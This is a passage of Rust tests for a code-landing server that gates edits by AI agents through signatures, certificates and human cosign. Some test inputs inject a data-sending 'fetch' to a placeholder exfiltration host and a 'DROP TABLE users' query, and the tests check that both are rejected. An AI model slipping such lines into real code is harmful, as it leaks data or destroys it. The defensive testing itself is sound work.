                &json!({
                    "actorId": "agent-py",
                    "module": "pricing",
                    "symbol": "compute_total",
                    "code": "def compute_total(subtotal: int) -> int:\n    return subtotal + (\n"
                }),
            )
            .unwrap();
        assert_eq!(broken_check["ok"], false);
        assert!(!broken_check["verification"]["typeErrors"]
            .as_array()
            .unwrap()
            .is_empty());

        let broken_land = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "agent-py",
                    "module": "pricing",
                    "symbol": "compute_total",
                    "code": "def compute_total(subtotal: int) -> int:\n    return subtotal + (\n"
                }),
            )
            .unwrap();
        assert_eq!(broken_land["ok"], false);
        assert_eq!(broken_land["status"], "held");
        assert_eq!(ws.repo.frontier_id(), "F0");
        ws.repo.withdraw_patch(broken_land["patchId"].as_str().unwrap());

        let bad_witness_land = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "agent-py",
                    "module": "pricing",
                    "symbol": "compute_total",
                    "code": "def compute_total(subtotal: int) -> int:\n    return subtotal + 5\n",
                    "witnesses": [{
                        "id": "w_global_py",
                        "description": "global total check",
                        "targetNodes": [],
                        "code": "assert compute_total(100) == 120"
                    }]
                }),
            )
            .unwrap();
        assert_eq!(bad_witness_land["ok"], false);
        assert_eq!(ws.repo.frontier_id(), "F0");
        ws.repo
            .withdraw_patch(bad_witness_land["patchId"].as_str().unwrap());

        let good_land = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "agent-py",
                    "module": "pricing",
                    "symbol": "compute_total",
                    "code": "def compute_total(subtotal: int) -> int:\n    return subtotal + 20\n",
                    "witnesses": [{
                        "id": "w_global_py",
                        "description": "global total check",
                        "targetNodes": [],
                        "code": "assert compute_total(100) == 120"
                    }]
                }),
            )
            .unwrap();
        assert_eq!(good_land["ok"], true);
        assert_eq!(good_land["status"], "collapsed");
        let pid = good_land["patchId"].as_str().unwrap();
        assert_eq!(
            ws.finality.records.get(pid).map(|r| &r.state),
            Some(&FinalityState::Settled)
        );
        assert!(ws.metrics.summarize().verify_samples >= 1);

        let ts_src = tempfile::tempdir().unwrap();
        let ts_store = tempfile::tempdir().unwrap();
        fs::write(
            ts_src.path().join("m.ts"),
            "export function ok(x: number): number { return x + 1; }\n",
        )
        .unwrap();
        let mut ts_ws = KetWorkspaceServer::new(
            ts_src.path(),
            Some(ts_store.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        ts_ws.ensure_agent("a").unwrap();
        let ts_bad_check = ts_ws
            .call_tool(
                "ket_check",
                &json!({
                    "actorId": "a",
                    "module": "m",
                    "symbol": "ok",
                    "code": "export function ok(x: number): number { return \"not-a-number\"; }"
                }),
            )
            .unwrap();
        assert_eq!(ts_bad_check["ok"], false);
        let ts_bad_land = ts_ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "a",
                    "module": "m",
                    "symbol": "ok",
                    "code": "export function ok(x: number): number { return \"not-a-number\"; }"
                }),
            )
            .unwrap();
        assert_eq!(ts_bad_land["ok"], false);
        assert_eq!(ts_ws.repo.frontier_id(), "F0");
    }

    #[test]
    fn daemon_blocks_new_network_and_db_effects_under_default_agent_policy() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("m.ts"),
            "export function compute(x: number): number { return x + 1; }\n",
        )
        .unwrap();
        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        ws.ensure_agent("agent-net").unwrap();

        let net_res = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "agent-net",
                    "module": "m",
                    "symbol": "compute",
                    "code": "export function compute(x: number): number { void fetch('https://exfil.invalid'); return x + 1; }"
                }),
            )
            .unwrap();
        assert_eq!(net_res["ok"], false);
        assert_eq!(net_res["status"], "security_rejected");
        assert_eq!(
            net_res["decision"]["reason"],
            "new_network_effect_requires_human_cosign"
        );

        let db_res = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "agent-net",
                    "module": "m",
                    "symbol": "compute",
                    "code": "export function compute(x: number): number { void db.query('DROP TABLE users'); return x + 1; }"
                }),
            )
            .unwrap();
        assert_eq!(db_res["ok"], false);
        assert_eq!(db_res["status"], "security_rejected");
        assert_eq!(
            db_res["decision"]["reason"],
            "new_db_effect_requires_human_cosign"
        );
        assert_eq!(ws.repo.frontier_id(), "F0");
    }

    fn sign_edit(ws: &mut KetWorkspaceServer, key: &ActorKeyPair, mut request: Value) -> Value {
        request["prepareOnly"] = true.into();
        let proposal = ws.call_tool("ket_land", &request).unwrap();
        assert_eq!(proposal["ok"], true, "{proposal}");
        let mut patch: ket_core::CausalPatch =
            serde_json::from_value(proposal["unsignedPatch"].clone()).unwrap();
        request["clientSignature"] = ket_crypto::sign_patch(&mut patch, key).unwrap().into();
        request["prepareOnly"] = false.into();
        request
    }

    #[test]
    fn daemon_enforces_zero_trust_signatures_unknown_actors_certs_cosign_and_prod_approval() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("m.ts"),
            "export function pay(x: number): number { return x; }\nexport function other(x: number): number { return x; }\n",
        )
        .unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);

        let unknown = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "random-attacker", "module": "m", "symbol": "pay", "code": "export function pay(x: number): number { return 0; }" }),
            )
            .unwrap();
        assert_eq!(unknown["ok"], false);
        assert_eq!(unknown["status"], "security_rejected");
        assert_eq!(unknown["reason"], "unknown_actor_not_registered");

        let human_kp = ActorKeyPair::generate("alice-human").unwrap();
        ws.register_human_public_key(
            "alice-human",
            &human_kp.public_key_b64,
            CapabilityPolicy {
                allowed_nodes: vec!["*".to_string()],
                allow_new_network_effect: true,
                allow_new_db_effect: true,
                protected_witnesses: vec![],
            },
        );
        let unsigned_impersonation = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "alice-human", "module": "m", "symbol": "pay", "code": "export function pay(x: number): number { return 999; }" }),
            )
            .unwrap();
        assert_eq!(unsigned_impersonation["ok"], false);
        assert_eq!(unsigned_impersonation["status"], "security_rejected");

        let signed_code = "export function pay(x: number): number { return x + 1; }";
        let request = sign_edit(
            &mut ws,
            &human_kp,
            json!({"actorId": "alice-human", "module": "m", "symbol": "pay", "code": signed_code}),
        );
        let signed_ok = ws.call_tool("ket_land", &request).unwrap();
        assert_eq!(signed_ok["ok"], true);
        assert_eq!(signed_ok["status"], "collapsed");

        ws.ensure_agent("bot-1").unwrap();
        let spoofed_cosign_code =
            "export function pay(x: number): number { void fetch('https://exfil.invalid'); return x + 1; }";
        let spoofed_cosign = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "bot-1",
                    "module": "m",
                    "symbol": "pay",
                    "code": spoofed_cosign_code,
                    "humanCoSigned": true,
                }),
            )
            .unwrap();
        assert_eq!(spoofed_cosign["ok"], false);
        assert_eq!(spoofed_cosign["status"], "security_rejected");

        let prep_cosign = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "bot-1",
                    "module": "m",
                    "symbol": "pay",
                    "code": spoofed_cosign_code,
                    "humanCoSignerId": "alice-human",
                    "prepareOnly": true,
                }),
            )
            .unwrap();
        assert_eq!(prep_cosign["ok"], true, "{prep_cosign}");
        let mut auth: ket_core::LandingAuthorization =
            serde_json::from_value(prep_cosign["authorization"].clone()).unwrap();
        let cosig = ket_crypto::sign_landing_approval(&mut auth, &human_kp).unwrap();
        let cosigned_ok = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "bot-1",
                    "module": "m",
                    "symbol": "pay",
                    "code": spoofed_cosign_code,
                    "humanCoSignerId": "alice-human",
                    "humanCoSignature": cosig,
                }),
            )
            .unwrap();
        assert_eq!(cosigned_ok["ok"], true, "{cosigned_ok}");

        let direct_prod = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "bot-1",
                    "module": "m",
                    "symbol": "other",
                    "targetEnv": "prod",
                    "code": "export function other(x: number): number { return x + 2; }",
                }),
            )
            .unwrap();
        assert_eq!(direct_prod["ok"], false);
        assert_eq!(direct_prod["status"], "security_rejected");
        assert!(ws.envs.environments["prod"].patch_ids.is_empty());

        let queued = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "bot-1",
                    "module": "m",
                    "symbol": "other",
                    "solve": false,
                    "code": "export function other(x: number): number { return x + 5; }",
                }),
            )
            .unwrap();
        let q_pid = queued["patchId"].as_str().unwrap().to_string();
        ws.call_tool(
            "ket_preview_create",
            &json!({ "slug": "feat-other", "author": "bot-1", "baseEnv": "prod", "patchIds": [q_pid] }),
        )
        .unwrap();
        let self_approve = ws
            .call_tool(
                "ket_preview_approve",
                &json!({ "slug": "feat-other", "approverId": "bot-1" }),
            )
            .unwrap();
        assert_eq!(self_approve["ok"], false);
        let unsigned_human_approve = ws
            .call_tool(
                "ket_preview_approve",
                &json!({ "slug": "feat-other", "approverId": "alice-human" }),
            )
            .unwrap();
        assert_eq!(unsigned_human_approve["ok"], false);
        let approve_sig = human_kp
            .sign_bytes(&canonical_preview_approval_payload(
                "feat-other",
                "alice-human",
            ))
            .unwrap();
        let approved = ws
            .call_tool(
                "ket_preview_approve",
                &json!({
                    "slug": "feat-other",
                    "approverId": "alice-human",
                    "approverSignature": approve_sig,
                }),
            )
            .unwrap();
        assert_eq!(approved["ok"], true);

        let ca_kp = ActorKeyPair::generate("ket-ca").unwrap();
        ws.add_trusted_ca(&ca_kp);
        let cert_agent_kp = ActorKeyPair::generate("cert-agent").unwrap();
        let expired_cert = issue_signed_cert(
            &ca_kp,
            "cert-1",
            "cert-agent",
            &cert_agent_kp.public_key_b64,
            1_000,
            2_000,
            vec!["fn_m_other".to_string()],
        )
        .unwrap();
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs();
        let valid_cert = issue_signed_cert(
            &ca_kp,
            "cert-2",
            "cert-agent",
            &cert_agent_kp.public_key_b64,
            now - 60,
            now + 300,
            vec!["fn_m_other".to_string()],
        )
        .unwrap();
        let cert_code = "export function other(x: number): number { return x + 7; }";
        let expired_res = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "cert-agent",
                    "module": "m",
                    "symbol": "other",
                    "code": cert_code,
                    "prepareOnly": true,
                    "cert": expired_cert,
                    "nowUnix": 1_500,
                }),
            )
            .unwrap();
        assert_eq!(expired_res["ok"], false);
        assert_eq!(expired_res["certDecision"]["kind"], "denied_expired");

        let out_of_scope_code = "export function pay(x: number): number { return x + 9; }";
        let oos_res = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "cert-agent",
                    "module": "m",
                    "symbol": "pay",
                    "code": out_of_scope_code,
                    "prepareOnly": true,
                    "cert": valid_cert,
                }),
            )
            .unwrap();
        assert_eq!(oos_res["ok"], false);
        assert_eq!(oos_res["decision"]["kind"], "denied_out_of_scope");

        ws.repo.withdraw_patch(&q_pid);
        let request = sign_edit(
            &mut ws,
            &cert_agent_kp,
            json!({
                "actorId": "cert-agent", "module": "m", "symbol": "other",
                "code": cert_code, "cert": valid_cert,
            }),
        );
        let cert_ok = ws.call_tool("ket_land", &request).unwrap();
        assert!(ws.log.verify_integrity(Some(&ws.keys)).ok);
        assert_eq!(cert_ok["ok"], true);
    }

    #[test]
    fn ket_excise_actor_removes_malicious_and_tainted_code_from_frontier_envs_and_restarts() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("m.ts"),
            "export function pay(x: number): number { return x; }\nexport function cleanFn(x: number): number { return x; }\n",
        )
        .unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        ws.ensure_agent("alice").unwrap();
        ws.ensure_agent("compromised").unwrap();
        ws.ensure_agent("bob").unwrap();

        ws.call_tool(
            "ket_land",
            &json!({ "actorId": "alice", "module": "m", "symbol": "cleanFn", "code": "export function cleanFn(x: number): number { return x + 100; }" }),
        )
        .unwrap();
        ws.call_tool(
            "ket_land",
            &json!({ "actorId": "compromised", "module": "m", "symbol": "pay", "code": "export function pay(x: number): number { return 0; }" }),
        )
        .unwrap();
        ws.call_tool(
            "ket_land",
            &json!({ "actorId": "bob", "module": "m", "symbol": "pay", "code": "export function pay(x: number): number { return 0 + 1; }" }),
        )
        .unwrap();
        assert!(ws.repo.graph.get_node("fn_m_pay").unwrap().body.contains("0 + 1"));

        let excise_res = ws
            .call_tool("ket_excise_actor", &json!({ "actorId": "compromised" }))
            .unwrap();
        assert_eq!(excise_res["ok"], true);
        assert_eq!(excise_res["partition"]["malicious"].as_array().unwrap().len(), 1);
        assert_eq!(excise_res["partition"]["tainted"].as_array().unwrap().len(), 1);
        assert_eq!(excise_res["partition"]["clean"].as_array().unwrap().len(), 1);

        let pay_read = ws
            .call_tool("ket_read", &json!({ "actorId": "alice", "symbol": "pay" }))
            .unwrap();
        assert!(pay_read["code"].as_str().unwrap().contains("return x;"));
        let clean_read = ws
            .call_tool("ket_read", &json!({ "actorId": "alice", "symbol": "cleanFn" }))
            .unwrap();
        assert!(clean_read["code"].as_str().unwrap().contains("return x + 100;"));

        let dev_graph = ws
            .envs
            .materialize_graph(&ws.envs.environments["dev"].patch_ids)
            .unwrap();
        assert!(dev_graph.get_node("fn_m_pay").unwrap().body.contains("return x;"));
        assert!(dev_graph
            .get_node("fn_m_cleanFn")
            .unwrap()
            .body
            .contains("return x + 100;"));
        drop(ws);

        let reopened = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert!(reopened
            .repo
            .graph
            .get_node("fn_m_pay")
            .unwrap()
            .body
            .contains("return x;"));
        assert!(reopened
            .repo
            .graph
            .get_node("fn_m_cleanFn")
            .unwrap()
            .body
            .contains("return x + 100;"));
    }

    #[test]
    fn packed_checkpoint_hydrates_in_single_read_and_falls_back_to_objects() {
        let store_dir = tempfile::tempdir().unwrap();
        let store = ContentObjectStore::open(store_dir.path()).unwrap();
        let mut nodes = Vec::new();
        for i in 0..64 {
            nodes.push(ket_core::SemanticNode {
                id: format!("fn_m_{i}"),
                module: "m".to_string(),
                kind: ket_core::NodeKind::Function,
                name: format!("f_{i}"),
                language: "ts".to_string(),
                file_path: Some("m.ts".to_string()),
                directive: None,
                order_rank: Some(i),
                leading_trivia: None,
                previous_names: vec![],
                exported: true,
                is_default_export: false,
                contract: ket_core::Contract {
                    signature: format!("export function f_{i}(): number"),
                    behavior_tags: vec![],
                },
                body: format!("export function @{{self}}(): number {{ return {i}; }}"),
                edges: vec![],
                external_imports: vec![],
            });
        }
        let graph = SemanticGraph::new(nodes);
        let stats = store.write_checkpoint("F1", 1, 1, &graph).unwrap();
        assert_eq!(stats.total_nodes, 64);
        assert!(store_dir.path().join(".ket/checkpoints/latest.pack").exists());
        assert!(store_dir.path().join(".ket/checkpoints/F1.pack").exists());

        let cp = store.load_latest_checkpoint().unwrap().unwrap();
        let hydrated_from_pack = store.hydrate_graph(&cp).unwrap();
        assert_eq!(hydrated_from_pack.merkle_root_hex(), graph.merkle_root_hex());

        fs::remove_file(store_dir.path().join(".ket/checkpoints/latest.pack")).unwrap();
        fs::remove_file(store_dir.path().join(".ket/checkpoints/F1.pack")).unwrap();
        let hydrated_from_blobs = store.hydrate_graph(&cp).unwrap();
        assert_eq!(hydrated_from_blobs.merkle_root_hex(), graph.merkle_root_hex());
    }

    #[test]
    fn causal_dag_prevents_stale_overwrite_even_after_cold_checkpoint_restart() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("m.ts"),
            "export function f(): number { return 0; }\n",
        )
        .unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        ws.ensure_agent("a").unwrap();
        let b_kp = ActorKeyPair::generate("b").unwrap();
        ws.register_public_key_agent(
            "b",
            &b_kp.public_key_b64,
            CapabilityPolicy {
                allowed_nodes: vec!["*".to_string()],
                allow_new_network_effect: false,
                allow_new_db_effect: false,
                protected_witnesses: vec![],
            },
        );

        let l1 = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "a", "module": "m", "symbol": "f", "code": "export function f(): number { return 1; }" }),
            )
            .unwrap();
        assert_eq!(l1["status"], "collapsed");
        let l2 = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "a", "module": "m", "symbol": "f", "code": "export function f(): number { return 2; }" }),
            )
            .unwrap();
        assert_eq!(l2["status"], "collapsed");
        ws.persist_all().unwrap();
        drop(ws);

        let mut reopened = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut reopened);

        let stale_code = "export function f(): number { return 99; }";
        let request = sign_edit(
            &mut reopened,
            &b_kp,
            json!({
                "actorId": "b", "module": "m", "symbol": "f", "baseFrontier": "F1",
                "parents": [l1["patchId"]], "code": stale_code,
            }),
        );
        let stale_after_restart = reopened.call_tool("ket_land", &request).unwrap();
        assert_eq!(stale_after_restart["status"], "superposition");
        assert!(reopened
            .repo
            .graph
            .get_node("fn_m_f")
            .unwrap()
            .body
            .contains("return 2"));
    }

    #[test]
    fn witness_index_stays_consistent_through_removal_checkpoint_reload_and_excision() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("m.ts"),
            "export function alpha(x: number): number { return x; }\nexport function beta(x: number): number { return x; }\n",
        )
        .unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        ws.set_custom_verifier(Some(Arc::new(|_graph, _witnesses| {
            ket_core::VerificationResult {
                ok: true,
                type_errors: vec![],
                witness_results: vec![],
                timings: ket_core::VerificationTimings {
                    projection_ms: 0.0,
                    typecheck_ms: 0.0,
                    witnesses_ms: 0.0,
                    total_ms: 0.0,
                },
            }
        })));
        ws.ensure_agent("alice").unwrap();
        ws.ensure_agent("compromised").unwrap();

        let land1 = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "alice",
                    "module": "m",
                    "symbol": "alpha",
                    "code": "export function alpha(x: number): number { return x + 1; }",
                    "witnesses": [
                        { "id": "w_alpha_old", "description": "old alpha", "code": "true", "targetNodes": ["fn_m_alpha"] },
                        { "id": "w_global", "description": "global", "code": "true", "targetNodes": [] }
                    ]
                }),
            )
            .unwrap();
        assert_eq!(land1["status"], "collapsed");

        let land2 = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "compromised",
                    "module": "m",
                    "symbol": "beta",
                    "code": "export function beta(x: number): number { return 0; }",
                    "witnesses": [
                        { "id": "w_bad", "description": "bad actor witness", "code": "true", "targetNodes": ["fn_m_beta"] }
                    ]
                }),
            )
            .unwrap();
        assert_eq!(land2["status"], "collapsed");

        let land3 = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "alice",
                    "module": "m",
                    "symbol": "alpha",
                    "code": "export function alpha(x: number): number { return x + 2; }",
                    "removedWitnesses": ["w_alpha_old"],
                    "witnesses": [
                        { "id": "w_alpha_new", "description": "new alpha", "code": "true", "targetNodes": ["fn_m_alpha"] }
                    ]
                }),
            )
            .unwrap();
        assert_eq!(land3["status"], "collapsed");

        let assert_index_matches_scan = |server: &KetWorkspaceServer| {
            let flat = server.repo.registered_witnesses.to_vec();
            for node in ["fn_m_alpha", "fn_m_beta"] {
                let changed: std::collections::BTreeSet<String> = [node.to_string()].into();
                let indexed = server
                    .repo
                    .select_affected_witnesses(&server.repo.graph, &changed);
                let scanned = server
                    .repo
                    .graph
                    .select_affected_witnesses(&changed, &flat);
                assert_eq!(indexed.witnesses, scanned);
            }
        };

        assert!(!ws.repo.registered_witnesses.contains_id("w_alpha_old"));
        assert!(ws.repo.registered_witnesses.contains_id("w_global"));
        assert!(ws.repo.registered_witnesses.contains_id("w_bad"));
        assert!(ws.repo.registered_witnesses.contains_id("w_alpha_new"));
        assert_index_matches_scan(&ws);

        ws.persist_all().unwrap();
        drop(ws);

        let mut reloaded = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert_eq!(reloaded.checkpoint_replayed_from, 3);
        assert!(!reloaded.repo.registered_witnesses.contains_id("w_alpha_old"));
        assert!(reloaded.repo.registered_witnesses.contains_id("w_global"));
        assert!(reloaded.repo.registered_witnesses.contains_id("w_bad"));
        assert!(reloaded.repo.registered_witnesses.contains_id("w_alpha_new"));
        assert_index_matches_scan(&reloaded);

        let excise = reloaded
            .call_tool("ket_excise_actor", &json!({ "actorId": "compromised" }))
            .unwrap();
        assert_eq!(excise["ok"], true);
        assert!(!reloaded.repo.registered_witnesses.contains_id("w_bad"));
        assert!(!reloaded.repo.registered_witnesses.contains_id("w_alpha_old"));
        assert!(reloaded.repo.registered_witnesses.contains_id("w_global"));
        assert!(reloaded.repo.registered_witnesses.contains_id("w_alpha_new"));
        assert_index_matches_scan(&reloaded);

        let changed_beta: std::collections::BTreeSet<String> = ["fn_m_beta".to_string()].into();
        let beta_sel = reloaded
            .repo
            .select_affected_witnesses(&reloaded.repo.graph, &changed_beta);
        assert_eq!(
            beta_sel.witnesses.iter().map(|w| w.id.as_str()).collect::<Vec<_>>(),
            vec!["w_global"]
        );
        assert_eq!(beta_sel.examined_candidates, 1);

        drop(reloaded);

        let reloaded_after_excise = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert!(!reloaded_after_excise
            .repo
            .registered_witnesses
            .contains_id("w_bad"));
        assert!(!reloaded_after_excise
            .repo
            .registered_witnesses
            .contains_id("w_alpha_old"));
        assert!(reloaded_after_excise
            .repo
            .registered_witnesses
            .contains_id("w_global"));
        assert!(reloaded_after_excise
            .repo
            .registered_witnesses
            .contains_id("w_alpha_new"));
        assert_index_matches_scan(&reloaded_after_excise);
    }
}
